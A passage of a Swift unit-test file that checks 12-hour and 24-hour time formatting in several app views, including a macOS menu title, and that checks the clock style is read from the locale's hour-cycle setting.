        XCTAssertEqual(InboxModel.clock(t, twelveHour: false), "14:02")
        XCTAssertEqual(InboxModel.clock(t, twelveHour: true), "2:02 PM")
        XCTAssertEqual(MachinesCopy.since(t, now: monday, twelveHour: true), "2:02 PM")
        XCTAssertEqual(MachinesCopy.since(t, now: monday, twelveHour: false), "14:02")
        let later = monday.addingTimeInterval(2 * 86400)
        XCTAssertEqual(MachinesCopy.since(t, now: later, twelveHour: true), "Mon 2:02 PM")
        XCTAssertEqual(MachinesCopy.since(t, now: later, twelveHour: false), "Mon 14:02")
        XCTAssertEqual(BriefingCopy.heading(at: t, since: "since 9:00", scheduled: false, twelveHour: true), "Mon 2:02 PM · since 9:00")
        XCTAssertEqual(BriefingCopy.heading(at: t, since: "since 9:00", scheduled: true, twelveHour: false), "Mon 14:02 · since 9:00 · scheduled")
        XCTAssertEqual(NightShiftSheet.when(t, twelveHour: true), "Mon 7 Dec 2:02 PM")
        XCTAssertEqual(NightShiftSheet.when(t, twelveHour: false), "Mon 7 Dec 14:02")
        #if os(macOS)
        XCTAssertEqual(MacSession.doneTitle(since: t, now: monday, twelveHour: true), "Done since 2:02 PM")
        XCTAssertEqual(MacSession.doneTitle(since: t, now: monday, twelveHour: false), "Done since 14:02")
        XCTAssertEqual(MacSession.doneTitle(since: t, now: later, twelveHour: true), "Done since Mon 2:02 PM", "the Mac menu")
        XCTAssertEqual(MacSession.doneTitle(since: t, now: later, twelveHour: false), "Done since Mon 14:02")
        #endif
    }

    func testTheDevicesChoiceIsReadFromItsHourCycle() {
        XCTAssertTrue(ClockStyle.twelveHour(Locale(identifier: "en_US")))
        XCTAssertFalse(ClockStyle.twelveHour(Locale(identifier: "en_GB")))
        XCTAssertFalse(ClockStyle.twelveHour(Locale(identifier: "en_US@hours=h23")), "the 24-hour switch on a US phone")
    }
}
